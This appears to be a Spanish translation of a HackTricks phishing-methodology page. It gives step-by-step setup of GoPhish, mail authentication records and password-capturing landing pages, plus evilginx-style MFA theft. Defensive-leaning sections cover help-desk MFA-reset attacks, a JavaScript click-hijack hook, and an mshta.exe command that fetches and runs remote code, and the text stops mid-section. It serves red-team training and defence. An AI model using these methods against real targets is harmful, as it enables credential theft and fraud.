# <span class="translation-source-anchor" id="phishing-methodology"></span>Metodología de phishing

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Metodología

1. Investigar a la víctima
   1. Seleccionar el **dominio de la víctima**.
   2. Realizar una enumeración web básica **buscando portales de inicio de sesión** que use la víctima y **decidir** cuál vas a **suplantar**.
   3. Usar algo de **OSINT** para **encontrar direcciones de correo electrónico**.
2. Preparar el entorno
   1. **Comprar el dominio** que vas a usar para la evaluación de phishing
   2. **Configurar los registros** relacionados con el servicio de correo electrónico (SPF, DMARC, DKIM, rDNS)
   3. Configurar el VPS con **gophish**
3. Preparar la campaña
   1. Preparar la **plantilla de correo electrónico**
   2. Preparar la **página web** para robar las credenciales
4. Lanzar la campaña!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Generar nombres de dominio similares o comprar un dominio de confianza

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Técnicas de variación de nombres de dominio

- **Palabra clave**: El nombre de dominio **contiene** una **palabra clave** importante del dominio original (p. ej., zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Subdominio con guion**: Cambiar el **punto por un guion** en un subdominio (p. ej., www-zelster.com).
- **Nuevo TLD**: El mismo dominio usando un **nuevo TLD** (p. ej., zelster.org)
- **Homoglifo**: **Sustituye** una letra del nombre de dominio por **letras de aspecto similar** (p. ej., zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Transposición:** **Intercambia dos letras** del nombre de dominio (p. ej., zelsetr.com).
- **Singularización/pluralización**: Añade o elimina una «s» al final del nombre de dominio (p. ej., zeltsers.com).
- **Omisión**: **Elimina una** de las letras del nombre de dominio (p. ej., zelser.com).
- **Repetición:** **Repite una** de las letras del nombre de dominio (p. ej., zeltsser.com).
- **Reemplazo**: Como los homoglifos, pero menos sigiloso. Reemplaza una de las letras del nombre de dominio, quizá por una letra cercana a la original en el teclado (p. ej., zektser.com).
- **Subdominio**: Introduce un **punto** dentro del nombre de dominio (p. ej., ze.lster.com).
- **Inserción**: **Inserta una letra** en el nombre de dominio (p. ej., zerltser.com).
- **Falta el punto**: Añade el TLD al nombre de dominio (p. ej., zelstercom.com).

**Herramientas automáticas**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Sitios web**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Inversión de bits

Existe la **posibilidad de que algunos bits almacenados o transmitidos se inviertan automáticamente** debido a diversos factores, como las erupciones solares, los rayos cósmicos o los errores de hardware.

Cuando este concepto se **aplica a las solicitudes DNS**, es posible que el **dominio recibido por el servidor DNS** no sea el mismo que el solicitado inicialmente.

Por ejemplo, la modificación de un solo bit en el dominio «windows.com» puede cambiarlo a «windnws.com».

Los atacantes pueden **aprovecharse de esto registrando varios dominios con inversión de bits** similares al dominio de la víctima. Su intención es redirigir a los usuarios legítimos a su propia infraestructura.

Para obtener más información, lee [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Compra un dominio de confianza

Puedes buscar en [https://www.expireddomains.net/](https://www.expireddomains.net) un dominio caducado que puedas usar.\
Para asegurarte de que el dominio caducado que vas a comprar **ya tenga un buen SEO** , puedes consultar cómo está clasificado en:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Descubrimiento de direcciones de correo electrónico

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100 % gratis)
- [https://phonebook.cz/](https://phonebook.cz) (100 % gratis)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Para **descubrir más** direcciones de correo electrónico válidas o **verificar las que** ya has encontrado, puedes comprobar si puedes aplicar fuerza bruta a los servidores SMTP de la víctima. [Aprende aquí a verificar o descubrir direcciones de correo electrónico](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Además, no olvides que, si los usuarios utilizan **algún portal web para acceder a su correo**, puedes comprobar si es vulnerable a la **fuerza bruta contra nombres de usuario** y explotar la vulnerabilidad si es posible.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Configuración de GoPhish

### <span class="translation-source-anchor" id="installation"></span>Instalación

Puedes descargarlo desde [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Descárgalo y descomprímelo en `/opt/gophish` y ejecuta `/opt/gophish/gophish`\
En la salida se te proporcionará una contraseña para el usuario admin en el puerto 3333. Por lo tanto, accede a ese puerto y usa esas credenciales para cambiar la contraseña de admin. Es posible que tengas que redirigir ese puerto a tu máquina local:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Configuración

**Configuración del certificado TLS**

Antes de este paso, ya deberías haber **comprado el dominio** que vas a usar, y este debe **apuntar** a la **IP del VPS** donde estás configurando **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Configuración del correo**

Comienza la instalación: `apt-get install postfix`

Luego, añade el dominio a los siguientes archivos:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Cambia también estas variables en `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Por último, modifica los archivos **`/etc/hostname`** y **`/etc/mailname`** para que contengan tu nombre de dominio y **reinicia tu VPS.**

Ahora, crea un **registro DNS A** de `mail.<domain>` que apunte a la **dirección IP** del VPS y un **registro DNS MX** que apunte a `mail.<domain>`

Ahora, probemos a enviar un correo electrónico:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Configuración de Gophish**

Detén la ejecución de Gophish y vamos a configurarlo.\
Modifica `/opt/gophish/config.json` de la siguiente manera (observa el uso de https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Configurar el servicio Gophish**

Para crear el servicio de Gophish, de modo que pueda iniciarse automáticamente y administrarse como un servicio, puedes crear el archivo `/etc/init.d/gophish` con el siguiente contenido:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Termina de configurar el servicio y compruébalo ejecutando:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Configuración del servidor de correo y del dominio

### <span class="translation-source-anchor" id="wait--be-legit"></span>Espera y actúa con legitimidad

Cuanto más antiguo sea un dominio, menos probabilidades habrá de que se detecte como spam. Por eso, deberías esperar todo el tiempo posible (al menos una semana) antes de la evaluación de phishing. Además, si añades una página sobre un sector con buena reputación, la reputación obtenida será mejor.

Ten en cuenta que, aunque tengas que esperar una semana, puedes terminar de configurarlo todo ahora.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Configurar el registro DNS inverso (rDNS)

Configura un registro rDNS (PTR) que resuelva la dirección IP del VPS en el nombre de dominio.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Registro del Marco de políticas del remitente (SPF)

Debes **configurar un registro SPF para el nuevo dominio**. Si no sabes qué es un registro SPF, [**lee esta página**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Puedes usar [https://www.spfwizard.net/](https://www.spfwizard.net) para generar tu política SPF (usa la IP del servidor VPS).

![Formulario del asistente SPF para generar un registro SPF para un dominio de phishing](<../../images/image (1037).png>)

Este es el contenido que debes establecer dentro de un registro TXT del dominio:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Registro DMARC (autenticación, informes y conformidad de mensajes basada en el dominio)

Debes **configurar un registro DMARC para el nuevo dominio**. Si no sabes qué es un registro DMARC, [**lee esta página**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Debes crear un nuevo registro DNS TXT que apunte al nombre de host `_dmarc.<domain>` con el siguiente contenido:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Correo identificado con claves de dominio (DKIM)

Debes **configurar DKIM para el nuevo dominio**. Si no sabes qué es un registro DKIM, [**lee esta página**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Este tutorial se basa en: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Debes concatenar los dos valores B64 que genera la clave DKIM:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Comprueba la puntuación de la configuración de tu correo electrónico

Puedes hacerlo usando [https://www.mail-tester.com/](https://www.mail-tester.com)\
Solo tienes que acceder a la página y enviar un correo electrónico a la dirección que te indiquen:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

También puedes **comprobar la configuración de tu correo electrónico** enviando un correo a `check-auth@verifier.port25.com` y **leyendo la respuesta** (para ello, tendrás que **abrir** el puerto **25** y consultar la respuesta en el archivo _/var/mail/root_ si envías el correo como usuario root).\
Comprueba que superas todas las pruebas:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

También podrías enviar un **mensaje a una cuenta de Gmail que controles** y comprobar los **encabezados del correo** en la bandeja de entrada de Gmail. `dkim=pass` debería aparecer en el campo de encabezado `Authentication-Results`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Eliminar de la lista negra de Spamhaus

La página [www.mail-tester.com](https://www.mail-tester.com) puede indicarte si tu dominio está bloqueado por Spamhaus. Puedes solicitar que eliminen tu dominio/IP en: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Eliminar de la lista negra de Microsoft

​​Puedes solicitar que eliminen tu dominio/IP en [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Crear y lanzar una campaña de GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Perfil de envío

- Establece un **nombre para identificar** el perfil del remitente
- Decide desde qué cuenta vas a enviar los correos de phishing. Sugerencias: _noreply, support, servicedesk, salesforce..._
- Puedes dejar en blanco el nombre de usuario y la contraseña, pero asegúrate de marcar «Ignorar errores de certificado»

![Crear e iniciar una campaña de GoPhish - Perfil de envío: Puedes dejar en blanco el nombre de usuario y la contraseña, pero asegúrate de marcar «Ignorar errores de certificado»](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Se recomienda usar la función «**Enviar correo electrónico de prueba**» para comprobar que todo funciona.\
> Recomendaría **enviar los correos electrónicos de prueba a direcciones de correo temporales de 10 minutos** para evitar que te incluyan en listas negras al hacer pruebas.

### <span class="translation-source-anchor" id="email-template"></span>Plantilla de correo electrónico

- Asigna un **nombre para identificar** la plantilla
- Luego escribe un **asunto** (nada extraño, solo algo que esperarías leer en un correo electrónico normal)
- Asegúrate de haber marcado «**Añadir imagen de seguimiento**»
- Escribe la **plantilla del correo electrónico** (puedes usar variables como en el siguiente ejemplo):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Ten en cuenta que **para aumentar la credibilidad del correo electrónico**, se recomienda usar una firma de algún correo electrónico del cliente. Algunas sugerencias:

- Envía un correo electrónico a una **dirección inexistente** y comprueba si la respuesta incluye alguna firma.
- Busca **direcciones de correo electrónico públicas** , como info@ex.com, press@ex.com o public@ex.com, envíales un correo y espera la respuesta.
- Intenta contactar con algún **correo electrónico válido que hayas descubierto** y espera la respuesta

![Perfil de envío - Plantilla de correo electrónico: Intenta contactar con algún correo electrónico válido que hayas descubierto y espera la respuesta](<../../images/image (80).png>)

> [!TIP]
> La plantilla de correo electrónico también permite **adjuntar archivos para enviarlos**. Si también quieres robar desafíos NTLM usando archivos o documentos especialmente diseñados, [lee esta página](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Página de destino

- Escribe un **nombre**
- **Escribe el código HTML** de la página web. Ten en cuenta que puedes **importar** páginas web.
- Marca **Capturar datos enviados** y **Capturar contraseñas**
- Configura una **redirección**

![Plantilla de correo electrónico - Página de destino: Marca Capturar datos enviados y Capturar contraseñas](<../../images/image (826).png>)

> [!TIP]
> Por lo general, tendrás que modificar el código HTML de la página y hacer algunas pruebas en local (quizá usando un servidor Apache) **hasta que te guste el resultado.** Luego, escribe ese código HTML en el cuadro.\
> Ten en cuenta que, si necesitas **usar recursos estáticos** para el HTML (quizá algunas páginas CSS y JS), puedes guardarlos en _**/opt/gophish/static/endpoint**_ y luego acceder a ellos desde _**/static/\<filename>**_

> [!TIP]
> Para la redirección, podrías **redirigir a los usuarios a la página web principal legítima** de la víctima, o redirigirlos, por ejemplo, a _/static/migration.html_ , poner una **rueda giratoria (**[**https://loading.io/**](https://loading.io)**) durante 5 segundos y luego indicar que el proceso se realizó correctamente**.

### <span class="translation-source-anchor" id="users--groups"></span>Usuarios y grupos

- Establecer un nombre
- **Importar los datos** (ten en cuenta que, para usar la plantilla del ejemplo, necesitas el nombre, los apellidos y la dirección de correo electrónico de cada usuario)

![Página de destino - Usuarios y grupos: Importar los datos (ten en cuenta que, para usar la plantilla del ejemplo, necesitas el nombre, los apellidos y la dirección de correo electrónico de cada usuario)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Campaña

Por último, crea una campaña y selecciona un nombre, la plantilla de correo electrónico, la página de destino, la URL, el perfil de envío y el grupo. Ten en cuenta que la URL será el enlace que se enviará a las víctimas.

Ten en cuenta que el **perfil de envío permite enviar un correo electrónico de prueba para ver cómo será el correo de phishing final**:

![Usuarios y grupos - Campaña: Ten en cuenta que el perfil de envío permite enviar un correo electrónico de prueba para ver cómo será el correo de phishing final](<../../images/image (192).png>)

Cuando todo esté listo, simplemente inicia la campaña!

## <span class="translation-source-anchor" id="website-cloning"></span>Clonación de sitios web

Si por alguna razón quieres clonar el sitio web, consulta la siguiente página:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Señuelo de reparación de certificados controlado por C2 en un sitio comprometido

El JavaScript inyectado en un sitio legítimo puede limitar un señuelo de tipo watering hole a los visitantes de Windows y al host previsto, y luego consultar un endpoint del operador antes de reemplazar la página. En un flujo observado, `GET /image-check?t=<datetime>` permitió que el servidor seleccionara visitantes por IP y geolocalización: **HTTP 200 mantuvo la página real**, mientras que la ausencia de respuesta hizo que una falsa advertencia de certificado de Chrome localizada la reemplazara. Esto es un reemplazo de página en el cliente, no un error de TLS del navegador; la rama en la que el C2 no está disponible es el señuelo, así que una comprobación fallida no deja la página intacta.<sup>[[16]](#references)</sup>

El botón **Instalar certificado** de la advertencia envió `POST /report-url` con JSON que contenía `window.location.href` e inició la descarga de un MSI. El usuario aún tenía que ejecutar el instalador. Tras su ejecución, la puerta trasera envió `/register-ip`; el servidor podía entonces devolver la respuesta de la página normal en visitas posteriores a ese host. Las tres solicitudes permiten distinguir la selección de visitantes, un clic y la ejecución; una descarga por sí sola no demuestra que se haya ejecutado el instalador.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Documentos y archivos con puerta trasera

En algunas evaluaciones de phishing (principalmente para equipos rojos), también querrás **enviar archivos que contengan algún tipo de puerta trasera** (quizás un C2 o simplemente algo que active una autenticación).\
Consulta la siguiente página para ver algunos ejemplos:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Phishing de MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Mediante proxy MitM

El ataque anterior es bastante ingenioso, ya que estás imitando un sitio web real y recopilando la información introducida por el usuario. Por desgracia, si el usuario no introdujo la contraseña correcta o si la aplicación que imitaste está configurada con 2FA, **esta información no te permitirá suplantar al usuario engañado**.

Aquí es donde herramientas como [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) y [**muraena**](https://github.com/muraenateam/muraena) resultan útiles. Esta herramienta te permitirá generar un ataque similar a un MitM. Básicamente, el ataque funciona de la siguiente manera:

1. **Imitas el formulario de inicio de sesión** de la página web real.
2. El usuario **envía** sus **credenciales** a tu página falsa y la herramienta las envía a la página web real, **comprobando si las credenciales funcionan**.
3. Si la cuenta está configurada con **2FA**, la página MitM lo solicitará y, una vez que el **usuario lo introduzca** , la herramienta lo enviará a la página web real.
4. Una vez que el usuario se autentique, tú, como atacante, habrás **capturado las credenciales, el 2FA, la cookie y cualquier información** de todas las interacciones que realice mientras la herramienta lleva a cabo un MitM.

### <span class="translation-source-anchor" id="via-vnc"></span>Mediante VNC

¿Y si, en lugar de **enviar a la víctima a una página maliciosa** con el mismo aspecto que la original, la enviaras a una **sesión VNC con un navegador conectado a la página web real**? Podrás ver lo que hace, robar la contraseña, el MFA utilizado, las cookies...\
Puedes hacerlo con [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Detectar la detección

Obviamente, una de las mejores formas de saber si te han descubierto es **buscar tu dominio en listas negras**. Si aparece en ellas, significa que de alguna manera se detectó que tu dominio era sospechoso.\
Una forma sencilla de comprobar si tu dominio aparece en alguna lista negra es usar [https://malwareworld.com/](https://malwareworld.com)

Sin embargo, hay otras formas de saber si la víctima **está buscando activamente actividades de phishing sospechosas en la red** , tal como se explica en:


{{#ref}}
detecting-phising.md
{{#endref}}

Puedes **comprar un dominio con un nombre muy similar** al dominio de la víctima **o generar un certificado** para un **subdominio** de un dominio bajo tu control **que contenga** la **palabra clave** del dominio de la víctima. Si la **víctima** realiza cualquier tipo de **interacción DNS o HTTP** con ellos, sabrás que **está buscando activamente** dominios sospechosos y tendrás que actuar con mucho sigilo.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Evaluar el phishing

Usa [**Phishious** ](https://github.com/Rices/Phishious)para evaluar si tu correo electrónico terminará en la carpeta de spam, si se bloqueará o si llegará correctamente.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Compromiso de identidad de alto contacto (restablecimiento de MFA por el servicio de asistencia)

Los grupos de intrusión modernos cada vez omiten más los señuelos por correo electrónico y **atacan directamente el flujo de trabajo del servicio de asistencia y recuperación de identidad** para eludir la MFA.  El ataque se basa por completo en «vivir de la tierra»: una vez que el operador consigue credenciales válidas, se mueve lateralmente con herramientas de administración integradas; no hace falta malware.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Flujo del ataque
1. Investigar a la víctima 
   * Recopilar datos personales y corporativos de LinkedIn, filtraciones de datos, GitHub público, etc.  
   * Identificar las identidades de alto valor (directivos, personal de TI, finanzas) y determinar el **proceso exacto del servicio de asistencia** para restablecer contraseñas o la MFA.
2. Ingeniería social en tiempo real  
   * Llamar por teléfono, contactar por Teams o chatear con el servicio de asistencia haciéndose pasar por el objetivo (a menudo con **identificación de llamada suplantada** o **voz clonada**).  
   * Proporcionar los datos personales identificables recopilados previamente para superar la verificación basada en conocimientos.  
   * Convencer al agente para que **restablezca el secreto de MFA** o realice un **SIM swap** en un número de móvil registrado.
3. Acciones inmediatas tras el acceso (≤60 min en casos reales)  
   * Establecer una posición inicial a través de cualquier portal web de SSO.  
   * Enumerar AD / AzureAD con herramientas integradas (sin instalar binarios):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Movimiento lateral con **WMI**, **PsExec** o agentes **RMM** legítimos ya permitidos en el entorno.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Detección y mitigación
* Trata la recuperación de identidad en el servicio de asistencia como una **operación privilegiada** : exige autenticación reforzada y la aprobación de un gerente.
* Implementa reglas de **detección y respuesta ante amenazas de identidad (ITDR)** / **UEBA** que generen alertas sobre:  
  * Cambio del método MFA + autenticación desde un dispositivo o una ubicación geográfica nuevos.  
  * Elevación inmediata de los privilegios de la misma identidad (usuario → administrador).  
* Graba las llamadas al servicio de asistencia y exige una **devolución de llamada a un número ya registrado** antes de cualquier restablecimiento.
* Implementa **acceso justo a tiempo (JIT) / acceso privilegiado** para que las cuentas recién restablecidas **no** hereden automáticamente tokens de alto privilegio.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Engaño a gran escala: envenenamiento SEO y campañas «ClickFix»
Los grupos delictivos comunes compensan el costo de las operaciones dirigidas con ataques masivos que convierten los **motores de búsqueda y las redes publicitarias en el canal de distribución**.<sup>[[6]](#references)</sup>

1. El **envenenamiento SEO / la publicidad maliciosa** impulsa un resultado falso, como `chromium-update[.]site`, hasta los primeros anuncios de búsqueda.
2. La víctima descarga un pequeño **cargador de primera etapa** (a menudo JS/HTA/ISO). Ejemplos observados por Unit 42:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. El cargador exfiltra cookies del navegador y bases de datos de credenciales; luego descarga un **cargador silencioso** que decide, *en tiempo real* , si despliega:
   * RAT (p. ej., AsyncRAT, RustDesk)
   * ransomware / limpiador de datos
   * componente de persistencia (clave Run del registro + tarea programada)

### <span class="translation-source-anchor" id="hardening-tips"></span>Consejos para reforzar la seguridad
* Bloquea los dominios registrados recientemente y aplica **filtrado avanzado de DNS / URL** también a los *anuncios de búsqueda* , además del correo electrónico.
* Restringe la instalación de software a paquetes MSI firmados o de la Store; prohíbe la ejecución de `HTA`, `ISO` y `VBS` mediante políticas.
* Supervisa los procesos secundarios de los navegadores que abren instaladores:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Busca LOLBins que los cargadores de primera etapa suelen abusar (p. ej., `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Secuestro del clic en el botón de descarga con transferencia a un TDS
Algunos portales de software falsos mantienen el `href` visible de descarga apuntando a la URL **real** de GitHub o de la versión publicada, pero secuestran la **primera** interacción del usuario mediante JavaScript y, en su lugar, envían a la víctima a una cadena de **sistema de distribución de tráfico (TDS)** .<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Características clave:
- El hook suele ejecutarse en la **fase de captura** (`true`) en `document`, por lo que se activa antes que los controladores del sitio.
- Chrome suele usar `mousedown` en lugar de `click` para vincular la redirección a un **gesto del usuario** válido y mejorar la elusión del bloqueador de ventanas emergentes.
- Algunas variantes abren previamente `about:blank` o sintetizan clics `<a target="_blank">` y solo después asignan la URL del TDS.
- Los límites del lado del navegador suelen almacenarse en `localStorage`, por lo que el **primer clic** puede llegar al malware, mientras que las actualizaciones o los reintentos recurren al enlace visible de apariencia legítima.
- El TDS puede filtrar según el referente, el dominio de entrada, la ubicación geográfica, la huella del navegador o del dispositivo, comprobaciones de VPN o centro de datos, el contexto del clic y los contadores por sesión, lo que hace que las reproducciones de los analistas no sean deterministas.

Ideas para los defensores:
- Compara el `href` **mostrado** con el destino de navegación **real** generado al hacer clic.
- Busca controladores `document.addEventListener(..., true)` que invoquen tanto `preventDefault()` como `stopImmediatePropagation()` alrededor de `window.open`, `about:blank` o clics sintéticos en anclas.
- Considera que los grupos de dominios de descarga de software recién registrados que cargan todos la misma etapa de CloudFront/JS constituyen un patrón de envenenamiento SEO/TDS de alta señal.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix desde páginas de verificación falsas + descargas LOLBAS que parecen archivos comprimidos
Algunas ramas del TDS terminan en una página de verificación falsa (del estilo Cloudflare/IUAM) que indica a la víctima que ejecute un binario de Windows de confianza como:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` ejecuta el **HTA/VBScript al inicio de la respuesta**, aunque la URL finja ser un archivo comprimido `.7z`; los datos de archivo añadidos pueden ser puro señuelo.
- Las etapas posteriores suelen seguir falseando el tipo de archivo (`.rtf` para PowerShell, `.asar` para Python, ZIP con binarios rellenados) y luego pasan a **la asignación manual de PE / ejecución en memoria**.
- Si estás respondiendo a una de estas cadenas, conserva **la red y la memoria desde la primera ejecución satisfactoria**: las reproducciones posteriores podrían mostrar solo una ruta benigna de instalador/SFX o fallar porque la entrega de la carga útil o de la clave estaba vinculada a la sesión TDS original.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Técnica de entrega de DLL mediante ClickFix (actualización CERT falsa)
* Señuelo: aviso clonado de un CERT nacional con un botón **Actualizar** que muestra instrucciones paso a paso para “solucionar” el problema. Se indica a las víctimas que ejecuten un archivo por lotes que descarga una DLL y la ejecuta mediante `rundll32`.<sup>[[12]](#references)</sup>
* Cadena de archivo por lotes típica observada:
  ```cmd
